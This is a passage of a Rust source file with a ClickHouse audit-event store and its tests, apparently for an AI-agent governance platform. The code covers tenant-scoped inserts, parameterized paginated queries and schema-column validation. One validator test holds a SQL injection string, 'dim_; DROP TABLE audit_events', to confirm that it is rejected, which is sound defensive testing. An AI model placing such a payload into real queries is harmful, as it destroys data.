                    wire.workspace_id = Some(scope.workspace_id);
                    wire.project_id = Some(scope.project_id);
                } else {
                    tracing::error!(
                        row_tenant_id = %r.tenant_id,
                        scope_tenant_id = %scope.tenant_id,
                        device_id = %r.device_id,
                        "WS-MC-06 cross-tenant device scope detected; \
                         leaving scope NULL"
                    );
                }
            } else if let Some(Some(scope)) = by_agent.get(&r.agent_id) {
                if scope.tenant_id == row_tenant_str {
                    wire.workspace_id = Some(scope.workspace_id);
                    wire.project_id = Some(scope.project_id);
                } else {
                    tracing::error!(
                        row_tenant_id = %r.tenant_id,
                        scope_tenant_id = %scope.tenant_id,
                        agent_id = %r.agent_id,
                        "WS-MC-06 cross-tenant agent scope detected; \
                         leaving scope NULL"
                    );
                }
            }

            if wire.project_id.is_none() {
                quarantined += 1;
            }

            insert
                .write(&wire)
                .await
                .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        }

        if quarantined > 0 {
            tracing::warn!(
                count = quarantined,
                "WS-MC-06 endpoint rows missing scope \
                 (device + agent both unresolved or cross-tenant); \
                 rows persisted with NULL workspace_id/project_id"
            );
        }

        insert
            .end()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        Ok(())
    }

    async fn query_endpoint_events(
        &self,
        filter: &EndpointEventFilter,
    ) -> Result<Vec<EndpointAuditRow>, AgentumError> {
        // Predicate ordering + injection posture live in the pure builder
        // so they can be unit-tested without a live ClickHouse. The body
        // search args are bound (`?`) positionally below — the builder
        // only emits the placeholder; the value never reaches the SQL
        // string.
        let conditions = build_endpoint_event_conditions(filter)?;
        let where_clause = format!("WHERE {}", conditions.join(" AND "));
        let limit = filter.limit.min(10_000);
        // R57 — pagination. `offset` is a server-shaped integer literal
        // (clamped to >= 0), never user-interpolated text, so inlining it
        // into the SQL is injection-safe. ClickHouse applies OFFSET against
        // the `ORDER BY occurred_at DESC` above for deterministic paging.
        let offset = filter.offset.unwrap_or(0).max(0);
        let sql = format!(
            "SELECT ?fields FROM endpoint_audit_events {where_clause} \
             ORDER BY occurred_at DESC LIMIT {limit} OFFSET {offset}{}",
            endpoint_substring_settings(filter),
        );

        // Positional bind sequence lives in `bind_endpoint_event_filter`
        // so query + count never drift (R57 positional-bind footgun).
        let q = bind_endpoint_event_filter(self.client.query(&sql), filter);
        let rows: Vec<EndpointAuditRowWire> = q
            .fetch_all::<EndpointAuditRowWire>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        Ok(rows.into_iter().map(EndpointAuditRow::from).collect())
    }

    async fn count_endpoint_events(
        &self,
        filter: &EndpointEventFilter,
    ) -> Result<u64, AgentumError> {
        // Same WHERE as `query_endpoint_events` (reuse the builder) but
        // `SELECT count()` and NO LIMIT/OFFSET — a real total for the
        // paginated envelope.
        let conditions = build_endpoint_event_conditions(filter)?;
        let where_clause = format!("WHERE {}", conditions.join(" AND "));
        let sql = format!(
            "SELECT count() FROM endpoint_audit_events {where_clause}{}",
            endpoint_substring_settings(filter),
        );
        let q = bind_endpoint_event_filter(self.client.query(&sql), filter);
        let total: u64 = q
            .fetch_one::<u64>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        Ok(total)
    }

    async fn count_endpoint_events_by_kind(
        &self,
        filter: &EndpointEventFilter,
    ) -> Result<Vec<(String, u64)>, AgentumError> {
        // Scope + time only — the dimension being counted (`kind`) is NOT
        // pre-filtered. `body_contains`/`body_substr` are None on the
        // count-by path, so `bind_endpoint_event_filter` binds exactly the
        // scope-prefix `?`s these conditions emit.
        let conditions = build_endpoint_scope_conditions(filter);
        let where_clause = format!("WHERE {}", conditions.join(" AND "));
        let sql = format!(
            "SELECT kind, count() AS c FROM endpoint_audit_events \
             {where_clause} GROUP BY kind ORDER BY c DESC",
        );
        let q = bind_endpoint_event_filter(self.client.query(&sql), filter);
        let rows: Vec<(String, u64)> = q
            .fetch_all::<(String, u64)>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        Ok(rows)
    }

    async fn count_endpoint_events_by_severity(
        &self,
        filter: &EndpointEventFilter,
    ) -> Result<Vec<(String, u64)>, AgentumError> {
        let conditions = build_endpoint_scope_conditions(filter);
        let where_clause = format!("WHERE {}", conditions.join(" AND "));
        let sql = format!(
            "SELECT severity, count() AS c FROM endpoint_audit_events \
             {where_clause} GROUP BY severity ORDER BY c DESC",
        );
        let q = bind_endpoint_event_filter(self.client.query(&sql), filter);
        let rows: Vec<(String, u64)> = q
            .fetch_all::<(String, u64)>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        Ok(rows)
    }
}

/// HARNESS-1 — Postgres URL for the ClickHouse-backed test modules.
///
/// These tests construct a real `ClickHouseAuditStore` and call `ensure_schema()`,
/// which reaches Postgres via `apply_all_agent_schemas` -> `list_all_live()`.
/// That call FAILS HARD by design (it is a startup path), so the historical
/// hardcoded `postgres://stub:stub@127.0.0.1:1/stub` meant every such test timed
/// out after 60s and failed the moment `CLICKHOUSE_URL` was actually set — i.e.
/// the tests passed only by being skipped. Honour a real URL when the environment
/// offers one, and keep the unreachable literal as the fallback for tests that
/// never touch the pool.
#[cfg(test)]
fn stub_pg_url() -> String {
    // Deliberately ONLY `TEST_DATABASE_URL`, never the ambient `DATABASE_URL`:
    // `ensure_schema()` APPLIES whatever live agent schemas that database holds
    // into the ClickHouse test DB, materialising `dim_<name>` columns. Adopting a
    // developer's working database would make these tests pass or fail depending
    // on which dimensions happen to be declared there.
    //
    // The database this points at should declare NO dimensions (an empty
    // `agent_schemas` is ideal).
    std::env::var("TEST_DATABASE_URL")
        .unwrap_or_else(|_| "postgres://stub:stub@127.0.0.1:1/stub".to_string())
}

#[cfg(test)]
mod schema_apply_tests {
    use super::*;

    #[test]
    fn validate_column_name_accepts_well_formed() {
        assert!(validate_column_name("dim_account_id").is_ok());
        assert!(validate_column_name("dim_x").is_ok());
        // 4-char prefix + 32-char suffix = 36 chars total. Boundary OK.
        let max = format!("dim_{}", "a".repeat(32));
        assert!(validate_column_name(&max).is_ok());
    }

    #[test]
    fn validate_column_name_rejects_malformed() {
        // Missing `dim_` prefix.
        assert!(matches!(
            validate_column_name("account_id"),
            Err(SchemaApplyError::InvalidColumn(_))
        ));
        // SQL injection attempt.
        assert!(matches!(
            validate_column_name("dim_; DROP TABLE audit_events"),
            Err(SchemaApplyError::InvalidColumn(_))
        ));
        // Uppercase character.
        assert!(matches!(
            validate_column_name("dim_Account"),
            Err(SchemaApplyError::InvalidColumn(_))
        ));
        // Empty suffix.
        assert!(matches!(
            validate_column_name("dim_"),
            Err(SchemaApplyError::InvalidColumn(_))
        ));
        // First suffix char must be a letter, not digit.
        assert!(matches!(
            validate_column_name("dim_1bad"),
            Err(SchemaApplyError::InvalidColumn(_))
        ));
        // Total suffix length > 32 (allow-list caps at 32 trailing chars).
        let too_long = format!("dim_{}", "a".repeat(33));
        assert!(matches!(
            validate_column_name(&too_long),
            Err(SchemaApplyError::InvalidColumn(_))
        ));
    }

    #[test]
    fn validate_codec_accepts_allow_list() {
        assert!(validate_codec("String").is_ok());
        assert!(validate_codec("LowCardinality(String)").is_ok());
        assert!(validate_codec("LowCardinality(Nullable(String))").is_ok());
        assert!(validate_codec("Nullable(String)").is_ok());
    }

    #[test]
    fn validate_codec_rejects_unknown() {
        assert!(matches!(
            validate_codec("String CODEC(ZSTD)"),
            Err(SchemaApplyError::UnsupportedCodec(_))
        ));
        assert!(matches!(
            validate_codec("MaterializedView"),
            Err(SchemaApplyError::UnsupportedCodec(_))
        ));
        assert!(matches!(
            validate_codec("Decimal(18,2)"),
            Err(SchemaApplyError::UnsupportedCodec(_))
        ));
    }

    #[test]
    fn schema_apply_error_display_templates() {
        assert_eq!(
            SchemaApplyError::InvalidColumn("bad".to_string()).to_string(),
            "invalid column name 'bad': must match ^dim_[a-z][a-z0-9_]{0,31}$"
        );
        assert_eq!(
            SchemaApplyError::UnsupportedCodec("Decimal".to_string()).to_string(),
            "unsupported codec 'Decimal'; allowed: String, LowCardinality(String), \
             LowCardinality(Nullable(String)), Nullable(String)"
        );
        assert_eq!(
            SchemaApplyError::CodecConflict {
                column: "dim_x".to_string(),
                existing: "String".to_string(),
                requested: "LowCardinality(String)".to_string(),
            }
            .to_string(),
            "codec conflict on column 'dim_x': existing=String, \
             requested=LowCardinality(String); codec changes are not supported, \
             retire the dimension first"
        );
        assert_eq!(
            SchemaApplyError::Audit("boom".to_string()).to_string(),
            "audit: boom"
        );
    }

    #[test]
    fn schema_apply_report_default_is_empty() {
        let r = SchemaApplyReport::default();
        assert!(r.added.is_empty());
    }

    // --- apply_agent_schema_inner tests (no ClickHouse) ----------------

    use agentum_identity_schema::{
        AgentSchema, ClickhouseHint, Dimension, PiiMode, Source, WhenMissing,
    };
    use std::collections::{BTreeMap, HashMap};
    use std::sync::Mutex;

    /// In-memory `SchemaApplyBackend` for unit tests. Pre-seed
    /// `existing_columns` to drive the codec-match / codec-conflict
    /// branches; pre-seed `default_kinds` to drive the
    /// already-MATERIALIZED short-circuit. `executed_alters` captures
    /// every emitted DDL string so assertions can verify the loop's
    /// outputs.
    struct MockBackend {
        existing_columns: HashMap<String, String>,
        default_kinds: HashMap<String, String>,
        executed_alters: Mutex<Vec<String>>,
    }

    impl MockBackend {
        fn empty() -> Self {
            Self {
                existing_columns: HashMap::new(),
                default_kinds: HashMap::new(),
                executed_alters: Mutex::new(Vec::new()),
            }
        }
    }

    #[async_trait]
    impl SchemaApplyBackend for MockBackend {
        async fn column_type(&self, column: &str) -> Result<Option<String>, AgentumError> {
            Ok(self.existing_columns.get(column).cloned())
        }
        async fn column_default_kind(&self, column: &str) -> Result<Option<String>, AgentumError> {
            // Mirror CH semantics: column-doesn't-exist short-circuits
            // before this is called; an existing column with no
            // default_kind row would surface as None (treated as
            // "needs MODIFY" by the apply loop).
            Ok(self.default_kinds.get(column).cloned())
        }
        async fn exec_alter(&self, sql: &str) -> Result<(), AgentumError> {
            self.executed_alters
                .lock()
                .expect("mock mutex poisoned")
                .push(sql.to_string());
            Ok(())
        }
    }

    fn dim_with_clickhouse(name: &str, column: &str, codec: &str, materialized: bool) -> Dimension {
        Dimension {
            name: name.to_string(),
            source: Source::Context {
                path: name.to_string(),
            },
            scoping: false,
            required: false,
            cedar: None,
            clickhouse: Some(ClickhouseHint {
                column: column.to_string(),
                codec: codec.to_string(),
                materialized,
            }),
            pii: PiiMode::None,
            when_missing: WhenMissing::Null,
            // US-3a/US-3b added `identity_key`/`display` to `Dimension`; this
            // pre-existing test helper predates them. Neither role applies to a
            // ClickHouse-column test fixture, so both are `false`.
            identity_key: false,
            display: false,
        }
    }

    fn three_dim_schema() -> AgentSchema {
        AgentSchema {
            version: 1,
            scoping_dimension: None,
            dimensions: vec![
                dim_with_clickhouse("a", "dim_a", "String", true),
                dim_with_clickhouse("b", "dim_b", "LowCardinality(String)", true),
                dim_with_clickhouse("c", "dim_c", "Nullable(String)", true),
            ],
            enrichments: BTreeMap::new(),
            entity_types: vec![],
            acl_sources: vec![],
        }
    }

    use chrono::TimeZone;

    /// Stub `PgAgentSchemaStore` for endpoint-audit tests that don't
    /// exercise the schema-apply path. Uses `connect_lazy` so no real
    /// database is contacted; the only requirement is that the URL parses.
    /// The default Any drivers are installed via `OnceLock` so the lazy
    /// connection's deferred resolution succeeds.
    fn stub_tenant_schema_store() -> Arc<PgAgentSchemaStore> {
        static DRIVERS: std::sync::OnceLock<()> = std::sync::OnceLock::new();
        DRIVERS.get_or_init(sqlx::any::install_default_drivers);
        let pool = sqlx::any::AnyPoolOptions::new()
            .max_connections(1)
            .connect_lazy(&crate::store::stub_pg_url())
            .expect("lazy-connect to stub postgres URL");
        PgAgentSchemaStore::new(pool)
    }

    /// Sibling of `stub_tenant_schema_store` for tests that need
    /// to construct a `ClickHouseAuditStore` but don't exercise the
    /// resolver path. Uses `connect_lazy` so no real Postgres is
    /// required; resolver `.resolve()` calls in tests will return
    /// errors → demoted to `None` by `resolve_scopes_for_*`, which is
    /// exactly the "no scope" path tests want here.
    fn stub_agent_resolver() -> Arc<AgentResolver> {
        static DRIVERS: std::sync::OnceLock<()> = std::sync::OnceLock::new();
        DRIVERS.get_or_init(sqlx::any::install_default_drivers);
        let pool = sqlx::postgres::PgPoolOptions::new()
            .max_connections(1)
            .connect_lazy(&crate::store::stub_pg_url())
            .expect("lazy-connect to stub postgres URL");
        AgentResolver::new(pool, 16, std::time::Duration::from_secs(60))
    }

    /// Sibling of `stub_agent_resolver` for the endpoint
    /// device-keyed resolver. Lazy-pg connect; resolver `.resolve()`
    /// calls return `sqlx::Error` which the writer demotes to `None`.
    /// Tests don't exercise the device→scope mapping; they exercise
    /// the writer's "both resolvers returned None → quarantine" path.
    fn stub_device_resolver() -> Arc<DeviceResolver> {
        static DRIVERS: std::sync::OnceLock<()> = std::sync::OnceLock::new();
        DRIVERS.get_or_init(sqlx::any::install_default_drivers);
        let pool = sqlx::postgres::PgPoolOptions::new()
            .max_connections(1)
            .connect_lazy(&crate::store::stub_pg_url())
            .expect("lazy-connect to stub postgres URL");
        DeviceResolver::new(pool, 16, std::time::Duration::from_secs(60))
    }

    /// Sibling of `stub_agent_resolver` for the tenant-tier resolver
    /// (TB1-followup). Lazy-pg connect; `.resolve()` returns "unknown" on
    /// the DB error, which is the safe-default tier these tests expect.
    fn stub_tier_resolver() -> Arc<agentum_core::tenant_tier_resolver::TenantTierResolver> {
        static DRIVERS: std::sync::OnceLock<()> = std::sync::OnceLock::new();
        DRIVERS.get_or_init(sqlx::any::install_default_drivers);
        let pool = sqlx::postgres::PgPoolOptions::new()
            .max_connections(1)
            .connect_lazy(&crate::store::stub_pg_url())
            .expect("lazy-connect to stub postgres URL");
        agentum_core::tenant_tier_resolver::TenantTierResolver::new(
            pool,
            16,
            std::time::Duration::from_secs(60),
        )
    }

    fn maybe_url() -> Option<String> {
        // HARNESS-1: these tests ALSO need Postgres (ensure_schema ->
        // apply_all_agent_schemas -> list_all_live). Without it they burn a 60s
        // pool timeout and then fail, which reads as "my change broke the tests".
        // Require both, and say which one is missing.
        if std::env::var("TEST_DATABASE_URL").is_err() {
            eprintln!(
                "TEST_DATABASE_URL unset; skipping (ClickHouse store tests also need \
                 Postgres for ensure_schema -> apply_all_agent_schemas)"
            );
            return None;
        }
        std::env::var("CLICKHOUSE_URL")
            .ok()
            .or_else(|| std::env::var("TEST_CLICKHOUSE_URL").ok())
    }

    fn sample_row(
        tenant_id: uuid::Uuid,
        device_id: uuid::Uuid,
        kind: &str,
        body_redacted: Option<&str>,
        pii_kinds: &[&str],
        occurred_at: DateTime<Utc>,
    ) -> EndpointAuditRow {
        EndpointAuditRow {
            tenant_id,
            // Test rows omit scope by default — the writer pre-
            // resolves via the (stub) AgentResolver. Tests exercising
            // scope explicitly override these after construction.
            workspace_id: None,
            project_id: None,
            fleet_id: None,
            device_id,
            agent_id: uuid::Uuid::new_v4(),
            event_id: uuid::Uuid::new_v4(),
            occurred_at,
            received_at: occurred_at,
            kind: kind.to_string(),
            severity: "info".to_string(),
            payload: serde_json::json!({"type": kind}).to_string(),
            body_redacted: body_redacted.map(str::to_string),
            pii_kinds: pii_kinds.iter().map(|s| s.to_string()).collect(),
            segment_id: uuid::Uuid::new_v4(),
            tenant_tier: "paid".to_string(),
            severity_band: String::new(),
            health_state: String::new(),
            anomaly_kind: String::new(),
        }
    }

    #[tokio::test]
    async fn apply_three_materialised_dimensions_adds_all_three() {
        let backend = MockBackend::empty();
        let report = apply_agent_schema_inner(&backend, &three_dim_schema())
            .await
            .expect("apply must succeed");
        assert_eq!(
            report.added,
            vec![
                "dim_a".to_string(),
                "dim_b".to_string(),
                "dim_c".to_string()
            ]
        );
        let alters = backend.executed_alters.lock().unwrap();
        assert_eq!(alters.len(), 3);
        // Spot-check the emitted DDL shape.
        // Emitted DDL must materialise from `dim_overflow` so the
        // dim columns track the canonical Map at insert time.
        assert!(
            alters[0]
                .contains("ADD COLUMN IF NOT EXISTS dim_a String MATERIALIZED dim_overflow['a']"),
            "expected MATERIALIZED ADD; got: {}",
            alters[0]
        );
    }

    #[tokio::test]
    async fn apply_skips_materialized_false_dimensions() {
        let mut schema = three_dim_schema();
        // Flip dim_b to materialized: false.
        schema.dimensions[1]
            .clickhouse
            .as_mut()
            .expect("clickhouse hint present")
            .materialized = false;
        let backend = MockBackend::empty();
        let report = apply_agent_schema_inner(&backend, &schema)
            .await
            .expect("apply must succeed");
        assert_eq!(report.added, vec!["dim_a".to_string(), "dim_c".to_string()]);
        let alters = backend.executed_alters.lock().unwrap();
        assert_eq!(alters.len(), 2);
        assert!(!alters.iter().any(|s| s.contains("dim_b")));
    }

    #[tokio::test]
    async fn apply_returns_codec_conflict_on_mismatch() {
        let mut existing = HashMap::new();
        existing.insert("dim_a".to_string(), "LowCardinality(String)".to_string());
        let mut backend = MockBackend::empty();
        backend.existing_columns = existing;
        // Schema asks for `String` on dim_a, but CH already has
        // `LowCardinality(String)`.
        let schema = three_dim_schema();
        let err = apply_agent_schema_inner(&backend, &schema)
            .await
            .expect_err("codec mismatch must error");
        match err {
            SchemaApplyError::CodecConflict {
                column,
                existing,
                requested,
            } => {
                assert_eq!(column, "dim_a");
                assert_eq!(existing, "LowCardinality(String)");
                assert_eq!(requested, "String");
            }
            other => panic!("expected CodecConflict, got {other:?}"),
        }
        // The mismatch must surface before any ALTER is emitted.
        assert!(backend.executed_alters.lock().unwrap().is_empty());
    }

    #[tokio::test]
    async fn apply_repairs_existing_columns_to_materialized() {
        // When a column was installed earlier with `DEFAULT ''`,
        // a re-install must re-emit it as MATERIALIZED so new rows
        // populate from `dim_overflow`. Codec matches → no error, no
        // entry in `added`, but a MODIFY COLUMN is emitted per dim.
        let mut existing = HashMap::new();
        existing.insert("dim_a".to_string(), "String".to_string());
        existing.insert("dim_b".to_string(), "LowCardinality(String)".to_string());
        existing.insert("dim_c".to_string(), "Nullable(String)".to_string());
        let mut backend = MockBackend::empty();
        backend.existing_columns = existing;
        let report = apply_agent_schema_inner(&backend, &three_dim_schema())
            .await
            .expect("apply must succeed");
        // Existing columns aren't reported as added — they were already there.
        assert!(report.added.is_empty());
        let alters = backend.executed_alters.lock().unwrap();
        assert_eq!(alters.len(), 3, "must MODIFY each existing dim column");
        assert!(
            alters
                .iter()
                .all(|s| s.contains("MODIFY COLUMN") && s.contains("MATERIALIZED dim_overflow[")),
            "every MODIFY must carry the MATERIALIZED expression; got: {alters:?}"
        );
        // Spot-check dim name → quoted literal mapping.
        assert!(alters
            .iter()
            .any(|s| s.contains("MODIFY COLUMN dim_a String MATERIALIZED dim_overflow['a']")));
    }

    #[tokio::test]
    async fn apply_skips_modify_when_already_materialized() {
        // When `system.columns.default_kind` already
        // reports `'MATERIALIZED'` for every dim column, the apply
        // loop must emit zero ALTERs on boot. Previously every reboot
        // issued `MODIFY COLUMN ... MATERIALIZED` redundantly.
        let mut existing = HashMap::new();
        existing.insert("dim_a".to_string(), "String".to_string());
        existing.insert("dim_b".to_string(), "LowCardinality(String)".to_string());
        existing.insert("dim_c".to_string(), "Nullable(String)".to_string());
        let mut default_kinds = HashMap::new();
        for col in ["dim_a", "dim_b", "dim_c"] {
            default_kinds.insert(col.to_string(), "MATERIALIZED".to_string());
        }
        let mut backend = MockBackend::empty();
        backend.existing_columns = existing;
        backend.default_kinds = default_kinds;
        let report = apply_agent_schema_inner(&backend, &three_dim_schema())
            .await
            .expect("apply must succeed");
        assert!(report.added.is_empty());
        let alters = backend.executed_alters.lock().unwrap();
        assert!(
            alters.is_empty(),
            "already-MATERIALIZED columns must emit no ALTERs; got: {alters:?}"
        );
    }

    #[tokio::test]
    async fn apply_modifies_when_default_kind_indicates_legacy_default() {
        // Older columns have `default_kind = 'DEFAULT'` (because
        // they were created with `DEFAULT ''`). The apply loop must
        // still MODIFY them so new inserts materialize from
        // `dim_overflow`. Verifies the probe doesn't over-skip.
        let mut existing = HashMap::new();
        existing.insert("dim_a".to_string(), "String".to_string());
        existing.insert("dim_b".to_string(), "LowCardinality(String)".to_string());
        existing.insert("dim_c".to_string(), "Nullable(String)".to_string());
        let mut default_kinds = HashMap::new();
        for col in ["dim_a", "dim_b", "dim_c"] {
            default_kinds.insert(col.to_string(), "DEFAULT".to_string());
        }
        let mut backend = MockBackend::empty();
        backend.existing_columns = existing;
        backend.default_kinds = default_kinds;
        let _ = apply_agent_schema_inner(&backend, &three_dim_schema())
            .await
            .expect("apply must succeed");
        let alters = backend.executed_alters.lock().unwrap();
        assert_eq!(alters.len(), 3, "legacy DEFAULT columns must be MODIFY'd");
        assert!(alters
            .iter()
            .all(|s| s.contains("MODIFY COLUMN") && s.contains("MATERIALIZED dim_overflow[")));
    }

    #[tokio::test]
    async fn endpoint_batch_insert_round_trips() {
        let Some(url) = maybe_url() else {
            eprintln!("CLICKHOUSE_URL unset; skipping endpoint_batch_insert_round_trips");
            return;
        };
        // Use a unique database per run so runs don't interfere.
        let db = format!("agentum_test_{}", uuid::Uuid::new_v4().simple());
        // Bootstrap database via a temp store on the default database.
        let bootstrap = ClickHouseAuditStore::new(
            &url,
            "default",
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        bootstrap
            .client
            .query(&format!("CREATE DATABASE IF NOT EXISTS {db}"))
            .execute()
            .await
            .expect("create database");

        let store = ClickHouseAuditStore::new(
            &url,
            &db,
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        store.ensure_endpoint_audit_schema().await.expect("schema");

        let tenant = uuid::Uuid::new_v4();
        let device = uuid::Uuid::new_v4();
        let now = Utc::now();
        let rows: Vec<EndpointAuditRow> = (0..100)
            .map(|i| {
                sample_row(
                    tenant,
                    device,
                    "decision_emitted",
                    None,
                    &[],
                    now - chrono::Duration::seconds(i),
                )
            })
            .collect();

        store.insert_endpoint_batch(&rows).await.expect("insert");

        let filter = EndpointEventFilter {
            tenant_id: Some(tenant),
            device_id: Some(device),
            agent_id: None,
            kind: None,
            from: now - chrono::Duration::hours(1),
            to: now + chrono::Duration::seconds(1),
            limit: 1000,
            body_contains: None,
            body_substr: None,
            payload_substr: None,
            exclude_kinds: None,
            ..Default::default()
        };
        let got = store.query_endpoint_events(&filter).await.expect("query");
        assert_eq!(got.len(), 100, "round-trip count mismatch");
        // Ordered occurred_at DESC.
        for win in got.windows(2) {
            assert!(win[0].occurred_at >= win[1].occurred_at, "ordering broken");
        }

        bootstrap
            .client
            .query(&format!("DROP DATABASE IF EXISTS {db}"))
            .execute()
            .await
            .ok();
    }

    /// Quarantine path. Both resolvers (lazy-pg stubs) fail
    /// to resolve any device/agent; rows MUST persist with NULL
    /// `workspace_id` and `project_id` columns. Asserts the fail-OPEN
    /// invariant for the endpoint audit writer (no row is dropped and
    /// no 5xx is returned to the device).
    #[tokio::test]
    async fn ws_mc_06_quarantine_persists_null_scope() {
        let Some(url) = maybe_url() else {
            eprintln!("CLICKHOUSE_URL unset; skipping ws_mc_06_quarantine_persists_null_scope");
            return;
        };
        let db = format!("agentum_test_{}", uuid::Uuid::new_v4().simple());
        let bootstrap = ClickHouseAuditStore::new(
            &url,
            "default",
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        bootstrap
            .client
            .query(&format!("CREATE DATABASE IF NOT EXISTS {db}"))
            .execute()
            .await
            .expect("create database");

        let store = ClickHouseAuditStore::new(
            &url,
            &db,
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        store.ensure_endpoint_audit_schema().await.expect("schema");

        let tenant = uuid::Uuid::new_v4();
        let device = uuid::Uuid::new_v4();
        let now = Utc::now();
        let mut row = sample_row(tenant, device, "decision_emitted", None, &[], now);
        // No caller-supplied scope — stubs return None → scope NULL.
        assert!(row.workspace_id.is_none());
        assert!(row.project_id.is_none());

        store
            .insert_endpoint_batch(std::slice::from_ref(&row))
            .await
            .expect("insert must succeed even when both resolvers miss");

        // Also assert with a caller-SUPPLIED scope: the writer must
        // discard it (forgery-surface invariant). Both resolvers miss
        // → scope columns persist as NULL regardless of input.
        row.event_id = uuid::Uuid::new_v4();
        row.workspace_id = Some(uuid::Uuid::new_v4());
        row.project_id = Some(uuid::Uuid::new_v4());
        store
            .insert_endpoint_batch(std::slice::from_ref(&row))
            .await
            .expect("insert with forged scope must succeed");

        // Read back via raw SQL (the public filter excludes the scope
        // columns from its returned shape; we want the underlying
        // ClickHouse-stored NULL).
        #[derive(clickhouse::Row, serde::Deserialize)]
        struct ScopeProbe {
            workspace_id: Option<uuid::Uuid>,
            project_id: Option<uuid::Uuid>,
        }
        let probes: Vec<ScopeProbe> = store
            .client
            .query(
                "SELECT workspace_id, project_id FROM endpoint_audit_events \
                 WHERE tenant_id = ? AND device_id = ?",
            )
            .bind(tenant)
            .bind(device)
            .fetch_all::<ScopeProbe>()
            .await
            .expect("scope probe");
        assert_eq!(probes.len(), 2, "expected 2 quarantined rows");
        for p in &probes {
            assert!(p.workspace_id.is_none(), "workspace_id must be NULL");
            assert!(p.project_id.is_none(), "project_id must be NULL");
        }

        bootstrap
            .client
            .query(&format!("DROP DATABASE IF EXISTS {db}"))
            .execute()
            .await
            .ok();
    }

    /// R32: `count_user_activity` rolls up `llm_call` → request_count and
    /// `llm_tool_call_*` → tool_call_count, grouped per (agent, user), and
    /// excludes rows with an empty `agent_user_id`. CH-gated.
    #[tokio::test]
    async fn count_user_activity_rolls_up_llm_and_tool_events() {
        use agentum_core::models::audit::AuditEventType;
        let Some(url) = maybe_url() else {
            eprintln!(
                "CLICKHOUSE_URL unset; skipping count_user_activity_rolls_up_llm_and_tool_events"
            );
            return;
        };
        let db = format!("agentum_test_{}", uuid::Uuid::new_v4().simple());
        let bootstrap = ClickHouseAuditStore::new(
            &url,
            "default",
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        bootstrap
            .client
            .query(&format!("CREATE DATABASE IF NOT EXISTS {db}"))
            .execute()
            .await
            .expect("create database");
        let store = ClickHouseAuditStore::new(
            &url,
            &db,
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        store.ensure_schema().await.expect("schema");

        let tenant = uuid::Uuid::new_v4().to_string();
        let agent = uuid::Uuid::new_v4().to_string();
        let user = uuid::Uuid::new_v4().to_string();

        // Build N=3 llm_call + M=2 tool-call events for (agent, user), plus
        // one llm_call with NO agent_user_id (must be excluded from the rollup).
        let mut events = Vec::new();
        let mk = |etype: AuditEventType, with_user: bool| AuditEvent {
            tenant_id: tenant.clone(),
            agent_id: agent.clone(),
            agent_user_id: if with_user { Some(user.clone()) } else { None },
            event_type: etype,
            ..AuditEvent::default()
        };
        for _ in 0..3 {
            events.push(mk(AuditEventType::LlmCall, true));
        }
        events.push(mk(AuditEventType::LlmToolCallAllowed, true));
        events.push(mk(AuditEventType::LlmToolCallBlocked, true));
        // Excluded: no agent_user_id.
        events.push(mk(AuditEventType::LlmCall, false));
        store.write_batch(&events).await.expect("write_batch");

        let counts = store
            .count_user_activity(&tenant, Utc::now() - chrono::Duration::hours(1))
            .await
            .expect("count_user_activity");

        // Exactly one (agent, user) group — the no-user event is excluded.
        assert_eq!(
            counts.len(),
            1,
            "expected one (agent,user) group: {counts:?}"
        );
        let row = &counts[0];
        assert_eq!(row.agent_id, agent);
        assert_eq!(row.agent_user_id, user);
        assert_eq!(row.request_count, 3, "request_count = llm_call count");
        assert_eq!(row.tool_call_count, 2, "tool_call_count = tool-call events");

        bootstrap
            .client
            .query(&format!("DROP DATABASE IF EXISTS {db}"))
            .execute()
            .await
            .ok();
    }

    /// US-5 (R2/a+b): `list_user_tool_usage` scopes the customer-path
    /// aggregation to a single `agent_user_id`, groups by `tool`, and splits
    /// allow-vs-deny via `event_count` / `denied_count` (`outcome = 'blocked'`).
    /// Events for a DIFFERENT user must not leak into the result. CH-gated.
    #[tokio::test]
    async fn list_user_tool_usage_scopes_to_user_and_splits_allow_deny() {
        use agentum_core::models::audit::AuditEventType;
        let Some(url) = maybe_url() else {
            eprintln!("CLICKHOUSE_URL unset; skipping list_user_tool_usage_scopes_to_user");
            return;
        };
        let db = format!("agentum_test_{}", uuid::Uuid::new_v4().simple());
        let bootstrap = ClickHouseAuditStore::new(
            &url,
            "default",
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        bootstrap
            .client
            .query(&format!("CREATE DATABASE IF NOT EXISTS {db}"))
            .execute()
            .await
            .expect("create database");
        let store = ClickHouseAuditStore::new(
            &url,
            &db,
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        store.ensure_schema().await.expect("schema");

        let tenant = uuid::Uuid::new_v4().to_string();
        let agent = uuid::Uuid::new_v4().to_string();
        let user = uuid::Uuid::new_v4().to_string();
        let other_user = uuid::Uuid::new_v4().to_string();

        let mk = |user_id: &str, tool: &str, outcome: &str| AuditEvent {
            tenant_id: tenant.clone(),
            agent_id: agent.clone(),
            agent_user_id: Some(user_id.to_string()),
            event_type: AuditEventType::LlmToolCallAllowed,
            tool: tool.to_string(),
            outcome: outcome.to_string(),
